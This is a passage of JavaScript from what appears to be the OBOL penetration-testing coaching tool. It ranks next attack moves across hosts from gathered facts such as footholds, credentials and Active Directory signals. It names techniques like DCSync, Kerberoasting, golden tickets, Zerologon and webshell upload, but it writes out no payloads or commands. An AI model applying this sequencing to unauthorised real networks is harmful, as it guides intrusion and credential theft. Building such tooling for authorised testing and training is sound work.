          var cIp = c && c.target;
          var isComp = !!(cIp && evaluateCompletionState(eng, cIp, c.facts, flagsOnAll).complete);
          if (cIp) hostCompMap[cIp] = isComp;
          if (!isComp) anyIncompleteHost = true;
          if (cIp && c.facts && c.facts.has) {
            var cf = c.facts;
            var tier = 0;
            if (cf.has('access.admin') || cf.has('access.system') || cf.has('access.root')) tier = 3;
            else if (cf.has('foothold.windows') || cf.has('foothold.linux') || cf.has('foothold.webshell')
              || cf.has('access.shell') || cf.has('access.desktop')
              || cf.has('winrm.authenticated') || cf.has('ssh.authenticated') || cf.has('rdp.authenticated')) tier = 2;
            else if (cf.has('credential.validated') || cf.has('smb.authenticated') || cf.has('ldap.authenticated') || cf.has('mssql.authenticated')) tier = 1;
            hostAccessTierMap[cIp] = tier;
          }
        });
        var latestActTgt = (Array.isArray(eng.activities) && eng.activities[0] && (eng.activities[0].target || (/^host:/.test(eng.activities[0].scope || '') ? eng.activities[0].scope.slice(5) : ''))) || '';
        var baseComp = computations.find(function (c) {
          return c && c.target && !hostCompMap[c.target] && !_isUnreachedPivotHost(eng, c.target) && (!hasAnyOpenHost || _hostOpenPorts(eng, c.target).length > 0 || !_hostHasPortScan(eng, c.target, []));
        }) || computations.find(function (c) {
          return c && c.target && !hostCompMap[c.target] && (!hasAnyOpenHost || _hostOpenPorts(eng, c.target).length > 0 || !_hostHasPortScan(eng, c.target, []));
        }) || computations.find(function (c) {
          return c && c.target && !hostCompMap[c.target];
        }) || (latestActTgt && computations.find(function (c) { return c && c.target === latestActTgt; }))
          || computations.find(function (c) {
          return c && c.target && !_isUnreachedPivotHost(eng, c.target) && (!hasAnyOpenHost || _hostOpenPorts(eng, c.target).length > 0 || !_hostHasPortScan(eng, c.target, []));
        }) || computations[0];
        var allFs = OBOL.store.factSet ? OBOL.store.factSet() : null;
        var allFactCount = allFs && allFs.kinds ? Object.keys(allFs.kinds()).length : baseComp.factCount;
        var result = Object.assign({}, baseComp, {target:null,targetContexts:computations,factCount:allFactCount});
        function _crossHostStagePriority(a, cHostTier, isDeferred, hostFacts, hostIp) {
          if (!a || isDeferred) return 0;
          var prod = a.produces || [];
          var isDegradedHost = !!(hostFacts && hostFacts.has && hostFacts.has('scan.nmap.degraded'));
          if (prod.indexOf('scan.nmap.quick') >= 0) return isDegradedHost ? 3.5 : 6.0;
          if (prod.indexOf('scan.nmap.version') >= 0) return isDegradedHost ? 3.4 : 5.5;
          var reqCredForVal = (a.requires_all || []).concat(a.requires_any || []).indexOf('credential.available') >= 0;
          if (prod.indexOf('credential.validated') >= 0 && (reqCredForVal || a.id === 'validate-credential' || a.id === 'rdp-enum')) return 5.0;
          if (a.transition === 'dcsync') return 4.5;
          if (cHostTier < 2 && hostFacts && hostFacts.has) {
            var aAllGates = (a.requires_all || []).concat(a.requires_any || []);
            var hasConfirmedLeadGate = aAllGates.some(function (k) {
              return hostFacts.has(k) && /^(?:vuln\.[a-z0-9_.-]+|http\.exposed|web\.exposed_artifact|web\.git_exposed|service\.web_terminal|web\.(?:sqli|lfi|cmdi|ssti|xxe|deserial|upload)_confirmed|web\.upload_form|web\.upload_point|ftp\.anon_write|loot\.ssh_key|credential\.ssh_key)$/.test(k);
            });
            var hasLeadPayoff = prod.some(function (p) { return /^(?:foothold\.|access\.shell$|web\.source$)/.test(p); });
            if (hasConfirmedLeadGate && hasLeadPayoff) return 4.2;
          }
          if (a.id === 'post-proof-loot-sweep' && cHostTier >= 3 && _hasUnrunPostProofSweep(eng, hostIp, hostFacts)) return 2.45;
          if (cHostTier >= 3) return 3.0;
          if (a.transition === 'map_graph') return 2.8;
          if (a.transition === 'map_acl') return _hasConfirmedAclLead(hostFacts) ? 2.7 : 2.0;
          if (prod.indexOf('tunnel.route') >= 0) return 2.6;
          if ((a.id === 'mssql-login' || a.id === 'mssql-linked-server') && _hasActionableUnprobedMssql(eng, hostIp, hostFacts)) return 2.5;
          return cHostTier || 0;
        }
        ['onFlow','comingUp','reportChecks'].forEach(function (section) {
          var picks = {}, entries = [];
          computations.forEach(function (c, hostIndex) {
            var cIp = c && c.target;
            var cOpen = cIp ? _hostOpenPorts(eng, cIp) : [];
            var isZeroPortScanned = !!(hasAnyOpenHost && cIp && cOpen.length === 0 && _hostHasPortScan(eng, cIp, cOpen));
            var isUnreachedPivot = !!(cIp && _isUnreachedPivotHost(eng, cIp));
            var isDegradedRetry = !!(c.facts && c.facts.has && c.facts.has('scan.nmap.degraded') && !isUnreachedPivot);
            var isDoneHost = !!(anyIncompleteHost && cIp && hostCompMap[cIp]);
            var baseOffset = isDegradedRetry ? 0 : ((isZeroPortScanned || isUnreachedPivot) ? 1000 : (isDoneHost ? 500 : 0));
            var rawHostTier = hostAccessTierMap[cIp] || 0;
            c[section].forEach(function (a, rank) {
              var prod = (a && a.produces) || [];
              var isPendingPivot = !!(isDoneHost && prod.indexOf('tunnel.route') >= 0 && c.facts && c.facts.has && c.facts.has('host.multihomed') && !_hasEstablishedPivotTunnel(eng, cIp));
              var isPendingLootSweep = !!(isDoneHost && a.id === 'post-proof-loot-sweep' && _hasUnrunPostProofSweep(eng, cIp, c.facts));
              var effRankOffset = (isPendingPivot || isPendingLootSweep) ? 0 : baseOffset;
              var effRank = rank + effRankOffset;
              var isDeferred = effRankOffset > 0;
              var curDoneHost = (isDoneHost && !isPendingPivot && !isPendingLootSweep) ? 1 : 0;
              var cHostTier = isDeferred ? 0 : rawHostTier;
              var stagePrio = _crossHostStagePriority(a, cHostTier, isDeferred, c.facts, cIp);
              var entryDef = isDeferred ? 1 : 0;
              if (a.id === nsSel.id && nsSel.target && picks[a.id] && picks[a.id].action.contextTarget === nsSel.target) return;
              if (a.id === nsSel.id && a.contextTarget === nsSel.target) { picks[a.id] = {action:a,doneHost:curDoneHost,isDeferred:entryDef,rank:effRank,stagePrio:stagePrio,hostTier:cHostTier,hostIndex:hostIndex}; return; }
              if (picks[a.id]) {
                if ((picks[a.id].doneHost || 0) < curDoneHost) return;
                if ((picks[a.id].doneHost || 0) === curDoneHost) {
                  if ((picks[a.id].isDeferred || 0) < entryDef) return;
                  if ((picks[a.id].isDeferred || 0) === entryDef) {
                    if ((picks[a.id].stagePrio || 0) > stagePrio) return;
                    if ((picks[a.id].stagePrio || 0) === stagePrio) {
                      if (picks[a.id].rank < effRank) return;
                      if (picks[a.id].rank === effRank) {
                        var prevCross = !!(picks[a.id].action.resolvedContext && picks[a.id].action.resolvedContext.selectionSource === 'cross-host-reuse');
                        var curCross = !!(a.resolvedContext && a.resolvedContext.selectionSource === 'cross-host-reuse');
                        if (prevCross !== curCross) {
                          if (!prevCross) return;
                        } else if (cHostTier <= (picks[a.id].hostTier || 0)) {
                          return;
                        }
                      }
                    }
                  }
                }
              }
              picks[a.id] = {action:a,doneHost:curDoneHost,isDeferred:entryDef,rank:effRank,stagePrio:stagePrio,hostTier:cHostTier,hostIndex:hostIndex};
            });
          });
          Object.keys(picks).forEach(function (id) { entries.push(picks[id]); });
          result[section] = entries.sort(function (a,b) { return (a.doneHost||0)-(b.doneHost||0) || (a.isDeferred||0)-(b.isDeferred||0) || (b.stagePrio||0)-(a.stagePrio||0) || a.rank-b.rank || (b.hostTier||0)-(a.hostTier||0) || a.hostIndex-b.hostIndex; }).map(function (e) { return e.action; });
        });
        return result;
      }
    }
    var facts = (targetIp && OBOL.store.factSetForTarget)
      ? OBOL.store.factSetForTarget(targetIp)
      : OBOL.store.factSet();
    return rankFor(facts, { target: targetIp });
  }
  // rankFor(facts, opts) is computeCoach generalized to ANY factset - the engagement-wide one for this coach and
  // the Hub anchor, or a single host's (factSetForTarget) for the per-target "Next Steps for this box"
  // panel - so every surface ranks moves the same way and shows the same prep steps. Report-only writeup
  // checks are split out; the frontier/phase are computed from the passed facts (correct per scope).
  function rankFor(facts, opts) {
    opts = opts || {};
    var eng = OBOL.store.active();
    var params = Object.assign({}, (eng && eng.params) || {});
    if (opts.target) params.target = opts.target;
    var context = null;
    if (OBOL.context) {
      var hosts = {};
      ((facts && facts.facts) || []).forEach(function (f) { if (/^host:/.test(f.scope || '') && f.scope !== 'host:target') hosts[f.scope.slice(5)] = true; });
      var contextTarget = opts.target || (Object.keys(hosts).length === 1 ? Object.keys(hosts)[0] : params.target);
      context = OBOL.context.resolve({engagement:eng,target:contextTarget,facts:facts,params:params,locus:'overview'});
      facts = context.facts; params = context.params;
    }
    var pack = OBOL.packs.actions();
    var curEpoch = (OBOL.pack && OBOL.pack.accessEpoch) ? OBOL.pack.accessEpoch(facts) : 'anon';
    var doneIds = OBOL.store.doneIdsForTarget ? OBOL.store.doneIdsForTarget(params.target, facts, eng) : {};

    var focus = (OBOL.profile && eng && eng.profile) ? OBOL.profile.profileFocus(eng.profile) : [];
    var flagsOn = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
    var ranked = (OBOL.pack.rankActions || OBOL.pack.nextActions)(facts, pack, { doneIds: doneIds, focusPrefixes: focus, noFlags: !flagsOn });
    var frontier = OBOL.phases.frontierIndex(facts);
    var onFlow = [], comingUp = [], reportChecks = [];
    function reportOnly(a) { return !!(OBOL.pack.isReportOnly && OBOL.pack.isReportOnly(a, pack)); }
    // Trap-doctor moves (gated on a pasted-error blocker.* fact, or producing only advice.*) are NOT cards
    // in the rail - their fix surfaces reactively in the field-notes canvas the moment the blocker mints.
    // Keeping them out of the grid is the de-clutter the redesign calls for; real exploit moves that happen
    // to key on a vuln.* fingerprint stay, because running them IS the next attack step.
    function isCanvasDoctor(a) {
      var gates = (a.requires_all || []).concat(a.requires_any || []);
      if (gates.some(function (k) { return /^blocker\./.test(k); })) return true;
      var prod = a.produces || [];
      return prod.length > 0 && prod.every(function (k) { return /^advice\./.test(k); });
    }
    var hasFoot = !!(facts && (facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('foothold.webshell')));
    // A move is actionable NOW only if it has a command you can actually run now: one that is neither
    // settled (already done), gated on a fact you have not earned, nor already tried in the current epoch.
    // A move whose every command still waits on an unearned fact or was already tried in this epoch drops
    // out of Ready Now rather than holding #1 with nothing left to run.
    var activeEng = OBOL.store.active() || {};
    var activeWsTokens = OBOL.workspace ? OBOL.workspace.tokens(activeEng) : {};
    function hasRunnableCommand(a) {
      if (a && a.id === 'flag-hunt-windows' && facts && facts.has('objective.root_flag') && !facts.has('objective.flag_located_local')) {
        var sweptUsersForLocal = ((activeEng && activeEng.activities) || []).some(function (act) {
          if (!act) return false;
          var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
          if (params && params.target && actTgt && actTgt !== params.target) return false;
          var c = String(act.command || '');
          return /(?:dir\s+\/b\s+\/s|Get-ChildItem|--spider\s+Users)/i.test(c) && /(?:local|user)\*?\.txt/i.test(c);
        });
        if (sweptUsersForLocal) return false;
      }
      var cmds = a.commands || []; if (!cmds.length) return true;
      var eng = activeEng;
      var loci = (OBOL.pack && OBOL.pack.moveCommandLoci) ? OBOL.pack.moveCommandLoci(a, facts) : null;
      var isFlagHunt = !!(OBOL.pack && OBOL.pack.isFlagHuntAction && OBOL.pack.isFlagHuntAction(a));
      for (var i = 0; i < cmds.length; i++) {
        var commandFacts = facts.forAction ? facts.forAction(a, cmds[i]) : facts;
        if (!a.eligible(commandFacts)) continue;
        if (!OBOL.pack.commandIsEligible(cmds[i], commandFacts, a)) continue;
        if (OBOL.pack.commandSettled(cmds[i], commandFacts)) continue;
        if (!hasFoot && OBOL.pack.commandExecutionLocus && OBOL.pack.commandExecutionLocus(cmds[i]) === 'onhost' && cmds[i].locus !== 'remote' && (isFlagHunt || (loci && loci.both))) continue;
        if (!hasFoot && loci && loci.both && OBOL.pack.commandLocus && OBOL.pack.commandLocus(cmds[i]) === 'onhost') continue;
        if (hasFoot && isFlagHunt && ((OBOL.pack.commandLocus && OBOL.pack.commandLocus(cmds[i]) === 'remote') || (OBOL.pack.commandExecutionLocus && OBOL.pack.commandExecutionLocus(cmds[i]) === 'remote'))) continue;
        var fillOpts = (a.id === 'validate-credential' || a.id === 'nmap-version-scripts' || a.id === 'nmap-vuln-scripts')
          ? fillOptsForTarget(eng, params, params.target, a)
          : { params: params, profile: eng.profile, workspace: activeWsTokens };
        var filled = OBOL.command.fillCommand(a, facts, fillOpts, i);
        if (cmdGated(filled)) continue;
        if (cmdWasTriedInEpoch(a, cmds[i], filled, eng, curEpoch, params.target, commandFacts._resolvedContext)) continue;
        return true;
      }
      return false;
    }
    var hasAdSignal = facts.has('ad.dc_candidate') || facts.has('ad.domain_known') || facts.has('ad.base_dn') ||
      facts.has('kerberos.reachable') || facts.has('ldap.reachable') ||
      facts.has('port:88') || facts.has('port:389') || facts.has('port:636') || facts.has('port:3268') ||
      // Downstream AD progress is itself conclusive AD signal: once you hold an attack path, ACL lead, domain
      // control, or DCSync loot, the engagement is unambiguously AD even if the discovery-phase port/domain
      // facts were never logged, so AD-only follow-ons (dcsync, etc.) belong in Ready Now, not Coming Up.
      facts.has('ad.control_paths') || facts.has('ad.acl_lead') || facts.has('ad.attack_paths') ||
      facts.has('ad.domain_control') || facts.has('loot.ntds') ||
      (facts.has('foothold.windows') && ((params && params.domain && String(params.domain).indexOf('.') > 0) || (eng && Array.isArray(eng.facts) && eng.facts.some(function (f) { return f && f.state === 'supported' && /^ad\./.test(f.kind); }))));
    function isAdOnlyMove(a) {
      if (!a || a.pack_id !== 'ad_2026_09') return false;
      if (a.id === 'rpc-endpoint-abuse' || (a.id === 'powerview-enum' && facts.has('foothold.windows'))) return false;
      if (/^(ad-|kerberoast|asrep-roast|bloodhound-|bloodyad-|dcsync|golden-ticket|silver-ticket|trust-enum|sccm-|wsus-abuse|certifried|adcs-|shadow-credentials|delegation-abuse|gmsa-read|laps-read|adidns-abuse|timeroasting|zerologon-|nopac|ms14-068|kerberos-|azuread-)/.test(a.id)) return true;
      var prod = a.produces || [];
      return prod.length > 0 && prod.every(function (k) { return /^(ad\.|kerberos\.|hash\.asrep|hash\.tgs|hash\.krbtgt|loot\.ntds|persistence\.domain|sccm\.)/.test(k); });
    }
    var hostScanPortsForAd = _hostOpenPorts(eng, params.target || '');
    var isNonDcMemberHost = (eng && Array.isArray(eng.targets) && eng.targets.length > 1)
      && hostScanPortsForAd.length > 0
      && !hostScanPortsForAd.some(function (p) { return p === 88 || p === 389 || p === 636 || p === 3268 || p === 3269 || p === 9389; })
      && !facts.has('ad.dc_candidate') && !facts.has('ad.domain_controller');
    function isDcServiceOnlyMove(a) {
      if (!a) return false;
      if (a.id === 'gpp-passwords' && !facts.has('smb.readable_share') && !facts.has('smb.content_accessible') && !facts.has('loot.files') && !facts.has('config.review')) return true;
      return /^(bloodyad-|kerberoast|asrep-roast|bloodhound-collect|ad-path-manual|ad-recycle-bin|ldap-deep-enum|trust-enum|dcsync|ad-acl-abuse|adidns-abuse|zerologon-|nopac|gmsa-read|laps-read)/.test(a.id);
    }
    var credSweepAlreadyComplete = (eng && Array.isArray(eng.targets) && eng.targets.length >= 2)
      && !hasUntestedHostForCred(eng, params);
    var hasZeroOpenPortsNoFoot = hostScanPortsForAd.length === 0
      && !facts.has('foothold.windows') && !facts.has('foothold.linux') && !facts.has('foothold.webshell')
      && !facts.has('access.shell') && !facts.has('access.admin') && !facts.has('access.system') && !facts.has('access.root')
      && !facts.has('credential.admin') && !facts.has('ad.control_paths') && !facts.has('ad.domain_control');
    var hasSmbSurface = facts.has('port:445') || facts.has('port:139')
      || hostScanPortsForAd.indexOf(445) >= 0 || hostScanPortsForAd.indexOf(139) >= 0
      || facts.has('smb.reachable') || facts.has('smb.authenticated') || facts.has('smb.shares')
      || facts.has('smb.null_session') || facts.has('smb.guest_session')
      || facts.has('smb.readable_share') || facts.has('smb.writable_share') || facts.has('smb.content_accessible');
    var activeTgtForRank = (OBOL.store && OBOL.store.activeTarget) ? OBOL.store.activeTarget() : (eng && eng.activeTarget);
    var isUnreachedPivotInOverview = !!(eng && params && params.target && !activeTgtForRank && _isUnreachedPivotHost(eng, params.target));
    var hasSmbSpideredLoot = facts.has('loot.files') && (typeof facts.values === 'function') && (facts.values('loot.files') || []).some(function (lf) {
      if (!lf) return false;
      if (lf.share || /spider|nxc|netexec|smb/i.test(String(lf.via || lf.tool || ''))) return true;
      return Array.isArray(lf.entries) && lf.entries.some(function (ent) { return ent && ent.share; });
    });
    ranked.forEach(function (a) {
      if (isCanvasDoctor(a)) return;                                       // doctor -> canvas only, never a card
      if (reportOnly(a)) { reportChecks.push(a); return; }                 // writeup check -> own group, never headlines
      if (isUnreachedPivotInOverview) { comingUp.push(a); return; }
      if (!hasAdSignal && isAdOnlyMove(a)) { comingUp.push(a); return; }
      if (hasZeroOpenPortsNoFoot && (isAdOnlyMove(a) || /^(?:lateral-exec|win-interactive-shell|responder-poison|mitm6-ipv6-takeover|smb-share-inventory|coerce-auth|gpp-passwords|spider-secrets|nxc-arsenal|smb-relay-setup|cred-reuse-sweep)$/.test(a.id))) { comingUp.push(a); return; }
      if (!hasSmbSurface && (a.id === 'smb-share-inventory' || (a.id === 'coerce-auth' && !facts.has('ad.dc_candidate')) || (a.id === 'gpp-passwords' && !facts.has('config.review') && !facts.has('loot.files')) || (a.id === 'spider-secrets' && !hasSmbSpideredLoot))) { comingUp.push(a); return; }
      if (isNonDcMemberHost && isDcServiceOnlyMove(a)) { comingUp.push(a); return; }
      if (a.id === 'cred-reuse-sweep' && credSweepAlreadyComplete) { comingUp.push(a); return; }
      if (_flagPrivilegeDenialInfo(a.id, facts, activeEng, curEpoch, params && params.target)) { comingUp.push(a); return; }
      if (OBOL.phases.prematurity(a, facts) === 0 && hasRunnableCommand(a)) onFlow.push(a); else comingUp.push(a);
    });
    var dryMap = {}, origIdx = {};
    var actsForDry = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    function hasCompletedNegativeDry(actId, tgtIp) {
      for (var di = 0; di < actsForDry.length; di++) {
        var da = actsForDry[di];
        if (!da) continue;
        if (actId === 'validate-credential' && typeof da.addedCount === 'number' && da.addedCount > 0) return false;
        if ((da.action_id || da.actionId) !== actId) continue;
        var daTgt = da.target || (/^host:/.test(da.scope || '') ? da.scope.slice(5) : '');
        if (tgtIp && daTgt && daTgt !== tgtIp && actId !== 'validate-credential') continue;
        if (curEpoch && da.epoch && da.epoch !== curEpoch && actId !== 'validate-credential') continue;
        var nonBlockerAdded = Array.isArray(da.produced)
          ? da.produced.some(function (k) { return k && !/^(?:blocker\.|credential\.validation$|host\.notable_program$)/.test(k); })
          : (typeof da.addedCount === 'number' && da.addedCount > 0);
        if (nonBlockerAdded) return false;
        if (String(da.stdout || da.sample || '') === '[OBOL: completed with no output / nothing found]') return true;
        if (da.outcome && da.outcome.retireMove) return true;
        var isSeqTriageStep = (actId === 'linux-custom-binary-triage' || actId === 'windows-custom-binary-triage')
          && da.outcome && da.outcome.retireMove === false
          && (actId === 'windows-custom-binary-triage' || /^\s*(?:file|ls|stat|ldd|readelf)\b/i.test(String(da.command || '')));
        if (!isSeqTriageStep && actId !== 'seimpersonate' && da.outcome && da.outcome.kind === 'completed-negative' && da.outcome.retireCommand) return true;
        if (da.outcome && da.outcome.kind === 'authorization-denied' && da.outcome.retireCommand && actId !== 'validate-credential' && actId !== 'bloodyad-acl' && actId !== 'ad-acl-abuse' && actId !== 'seimpersonate') return true;
      }
      return false;
    }
    if (onFlow.length > 1 && OBOL.command && typeof OBOL.command.moveDryTriesInEpoch === 'function') {
      onFlow.forEach(function (a, idx) {
        origIdx[a.id] = idx;
        var isGuidedSeq = !!(OBOL.pack && typeof OBOL.pack.isGuidedSequenceMove === 'function' ? OBOL.pack.isGuidedSequenceMove(a) : a.stepper);
        var isMultiCmdSticky = isGuidedSeq || !!(a && a.sequence) || /^(?:dump-secrets|validate-credential|windows-enum|linux-enum|windows-old-hives|flag-hunt-windows|flag-hunt-linux|flag-hunt-root-windows|flag-hunt-root-linux|redis-rogue-server-rce|sudo-abuse|jenkins-cli-fileread|redis-enum|mysql-loot|recon-smb-anon|sqlmap-automation)$/.test(a.id);
        var negDry = hasCompletedNegativeDry(a.id, params.target);
        var isStickyMultiAngle = (isMultiCmdSticky || a.id === 'seimpersonate') && !negDry;
        var hasConfirmedVulnGate = !!(facts && ((a.requires_any || []).concat(a.requires_all || [])).some(function (r) {
          return /^vuln\./.test(r) && facts.has(r);
        }));
        var rawDry = OBOL.command.moveDryTriesInEpoch(a, facts, eng, curEpoch, params.target);
        if (negDry && rawDry === 0) rawDry = 1;
        var hasUntriedVulnSibling = hasConfirmedVulnGate && Array.isArray(a.commands) && a.commands.length >= 2 && rawDry > 0 && rawDry < a.commands.length;
        dryMap[a.id] = (a.id === 'dump-secrets') ? (rawDry < 3 ? 0 : rawDry) : (((isStickyMultiAngle && rawDry < (a.id === 'seimpersonate' ? 4 : 5)) || hasUntriedVulnSibling) ? 0 : rawDry);
      });
      onFlow = onFlow.slice().sort(function (a, b) {
        var da = dryMap[a.id] || 0, db = dryMap[b.id] || 0;
        if (da !== db) return da - db;
        return (origIdx[a.id] || 0) - (origIdx[b.id] || 0);
      });
    }
    var locked = OBOL.pack.lockedActions(facts, pack);

    // Scope lens: filter the visible moves to the chosen syllabus level. Count what the lens hides so the
    // operator always knows there's more one click away (never a silent disappearance).
    var lens = lensGet();
    function inLens(a) { return scopeAllowed(a.scope, lens); }
    var hiddenBy = 0;
    function applyLens(arr) { var kept = arr.filter(inLens); hiddenBy += arr.length - kept.length; return kept; }
    onFlow = applyLens(onFlow);
    comingUp = applyLens(comingUp);
    reportChecks = applyLens(reportChecks);
    locked = locked.filter(function (p) { if (inLens(p.action)) return true; hiddenBy++; return false; });

    // Campaign filter: focus moves aligned to the selected scenario attack path
    var campId = campaignGet();
    var campTrack = (OBOL.CAMPAIGN_TRACKS || {})[campId] || null;
    var hiddenByCamp = 0;
    if (campTrack) {
      var campActions = {};
      (campTrack.phases || []).forEach(function (ph) {
        (ph.actions || []).forEach(function (aid) { campActions[aid] = true; });
      });
      function inCamp(a) { return !!campActions[a.id]; }
      var filterCamp = function (arr) {
        var kept = arr.filter(inCamp);
        hiddenByCamp += arr.length - kept.length;
        return kept;
      };
      onFlow = filterCamp(onFlow);
      comingUp = filterCamp(comingUp);
      reportChecks = filterCamp(reportChecks);
      locked = locked.filter(function (p) { if (inCamp(p.action)) return true; hiddenByCamp++; return false; });
    }

    var factCount = Object.keys(facts.kinds()).length;
    var phaseName = OBOL.phases.PHASES[frontier] || 'recon';
    var vcResolvedForRank = (eng && hasUntestedHostForCred(eng, params)) ? resolveActiveOrUntestedCred(eng, params) : null;
    var vcCredObj = vcResolvedForRank && vcResolvedForRank.credObj;
    var vcMatchesForHost = _credMatchesForHost(eng, params && params.target, vcCredObj);
    var targetAlreadyAuthenticated = !!(facts && (facts.has('ssh.authenticated') || facts.has('winrm.authenticated') || facts.has('rdp.authenticated') || facts.has('smb.authenticated') || facts.has('credential.validated')));
    var targetAlreadyAdmin = !!(facts && (facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')));
    var vcManualIdForRank = (eng && params && params.target && OBOL.context && typeof OBOL.context.manualSelectedId === 'function')
      ? OBOL.context.manualSelectedId(eng, params.target)
      : '';
    var vcIsManualUntested = !!(vcManualIdForRank && !targetAlreadyAdmin && vcCredObj && (
      vcCredObj.id === vcManualIdForRank
      || (Array.isArray(vcCredObj.altIds) && vcCredObj.altIds.indexOf(vcManualIdForRank) >= 0)
    ));
    var vcOtherHostLocal = !!(vcCredObj && vcCredObj.accountType === 'local' && !vcCredObj.domain
      && ((vcCredObj.originHost && vcCredObj.originHost !== params.target)
        || (vcCredObj.scope && /^host:/.test(vcCredObj.scope) && vcCredObj.scope !== ('host:' + params.target))
        || (vcCredObj.targetBinding && !_credMatchesForHost(eng, params.target, { forHost: vcCredObj.targetBinding }))));
    var vcIsLocalOrAdminEscalation = (!hasFoot && !targetAlreadyAuthenticated) || vcIsManualUntested || !!(vcCredObj && !vcOtherHostLocal && (
      vcCredObj.originHost === params.target
      || vcCredObj.scope === ('host:' + params.target)
      || vcMatchesForHost
      || (vcCredObj.domain && /^(?:administrator|admin|root)$/i.test(vcResolvedForRank.userBare || ''))
    ));
    var hasUnrecDegTarget = !!(facts && typeof facts.values === 'function' && (facts.values('scan.nmap.degraded') || []).some(function (dv) {
      return dv && !dv.quickRecovered;
    }));
    var targetZeroPortScanned = !!(eng && params && params.target && ((_hostOpenPorts(eng, params.target).length === 0 && (_hostHasPortScan(eng, params.target, []) || hasUnrecDegTarget)) || isUnreachedPivotInOverview));
    var hostDoneForVc = !!(eng && evaluateCompletionState(eng, params && params.target, facts, true).complete);
    var vcFocusCredStatus = (vcResolvedForRank && vcCredObj && params && params.target)
      ? _hostCredStatus(eng, params.target, vcResolvedForRank.userBare, vcResolvedForRank.credId, vcCredObj)
      : null;
    var vcNeedsSweepOnTarget = !!(vcFocusCredStatus && !targetZeroPortScanned && !hostDoneForVc && vcIsLocalOrAdminEscalation && vcFocusCredStatus.needsSweep);
    var vcSuppressedOnFocusTarget = !!(params && params.target && vcCredObj && vcFocusCredStatus && !vcFocusCredStatus.needsSweep && !vcIsManualUntested);
    var hasOverrideUntested = !!(vcResolvedForRank && vcResolvedForRank.overrideParams && !hostDoneForVc && !vcSuppressedOnFocusTarget && ((!hasFoot && !targetAlreadyAuthenticated) || vcNeedsSweepOnTarget));
    if (eng && !targetZeroPortScanned && !hostDoneForVc && !vcSuppressedOnFocusTarget && ((!hasFoot && !targetAlreadyAuthenticated) || vcNeedsSweepOnTarget) && ((Array.isArray(eng.targets) && eng.targets.length >= 2) || hasOverrideUntested || vcNeedsSweepOnTarget) && !doneIds['validate-credential']) {
      var vcScopeStarted = !!(facts && (facts.has('engagement.scope_defined') || facts.has('ports.open') || facts.has('host.up') || hasFoot));
      var vcAct = onFlow.filter(function (a) { return a.id === 'validate-credential'; })[0]
        || (vcScopeStarted ? pack.filter(function (a) { return a.id === 'validate-credential' && inLens(a) && (!campTrack || inCamp(a)); })[0] : null);
      var vcDry = (dryMap && typeof dryMap['validate-credential'] === 'number')
        ? dryMap['validate-credential']
        : ((vcAct && OBOL.command && typeof OBOL.command.moveDryTriesInEpoch === 'function')
          ? OBOL.command.moveDryTriesInEpoch(vcAct, facts, eng, curEpoch, params.target)
          : 0);
      var vcIsNativeToTarget = !!(vcCredObj && (vcCredObj.originHost === params.target || vcCredObj.scope === ('host:' + params.target) || vcMatchesForHost));
      var isStandaloneNonAdTarget = !!(facts && !facts.has('ad.dc_candidate') && !facts.has('ad.domain_known') && !facts.has('kerberos.reachable') && !facts.has('ldap.reachable') && !facts.has('port:88') && !facts.has('port:389') && !facts.has('smb.reachable') && !facts.has('winrm.reachable') && !facts.has('port:445') && !facts.has('port:5985') && !facts.has('tunnel.reachable_via_pivot'));
      var hasWebPanelValAct = onFlow.some(function (a) { return a && a.id === 'validate-web-panel'; });
      if (vcAct && !hasWebPanelValAct && (vcIsNativeToTarget || !isStandaloneNonAdTarget) && !hasCompletedNegativeDry('validate-credential', params.target) && (hasOverrideUntested || vcNeedsSweepOnTarget || vcDry === 0) && hasUntestedHostForCred(eng, params)) {
        onFlow = onFlow.filter(function (a) { return a.id !== 'validate-credential'; });
        comingUp = comingUp.filter(function (a) { return a.id !== 'validate-credential'; });
        var insertAt = 0;
        var vcHasOnlySshOrFtpUntested = !!(vcFocusCredStatus && Array.isArray(vcFocusCredStatus.untestedProtocols) && vcFocusCredStatus.untestedProtocols.length > 0 && vcFocusCredStatus.untestedProtocols.every(function (up) { return up === 'ssh' || up === 'ftp'; }));
        var vcNativeSshKeyPresent = !!(facts && typeof facts.values === 'function' && (facts.values('loot.ssh_key') || []).concat(facts.values('credential.ssh_key') || []).some(function (v) { return v && !v.unvalidatedOnTarget && !v.reuseHypothesis; }));
        var hasLsassDumpForVc = hasHostScopedLsassDump(facts, params.target, eng);
        var hasInitialDump = !!(facts && (facts.has('loot.ntds') || ((facts.has('loot.sam') || facts.has('loot.lsa')) && hasLsassDumpForVc)) && (dryMap['dump-secrets'] || 0) === 0);
        var keepFocusedDumpFirst = !!(nsSel && nsSel.id === 'dump-secrets' && !doneIds['dump-secrets'] && (!facts || !facts.has('loot.ntds')));
        var allowFlagBeforeVc = !!(hasFoot || (facts && (facts.has('access.admin') || facts.has('access.system') || facts.has('access.root') || facts.has('loot.ntds') || facts.has('winrm.authenticated') || facts.has('ssh.authenticated') || facts.has('rdp.authenticated')))) && !hostDoneForVc;
        var anyHostCompromisedForVc = !!(eng && Array.isArray(eng.facts) && eng.facts.some(function (f) {
          return f && f.state === 'supported' && /^(?:foothold\.|access\.(?:shell|admin|system|root))$/.test(f.kind || '');
        }));
        while (insertAt < onFlow.length && (
          /^nmap-(?:fast-open-ports|version-scripts)$/.test(onFlow[insertAt].id)
          || (!vcIsNativeToTarget && !anyHostCompromisedForVc && !hostDoneForVc && !hasFoot && facts && !facts.has('ad.domain_known') && facts.has('scan.nmap.version') && onFlow[insertAt].id === 'nmap-vuln-scripts')
          || (!hasFoot && !hostDoneForVc && onFlow[insertAt].id === 'ftp-webroot-upload-webshell' && (dryMap['ftp-webroot-upload-webshell'] || 0) === 0
            && facts && (facts.has('ftp.authenticated') || facts.has('ftp.anon_write')) && (facts.has('http.reachable') || facts.has('https.reachable') || facts.has('port:80') || facts.has('port:443') || facts.has('port:8080'))
            && (!facts.has('ftp.listing_empty') && (!facts.has('ftp.files') || facts.has('ftp.anon_write') || facts.has('config.review')))
            && (!vcIsNativeToTarget || vcHasOnlySshOrFtpUntested))
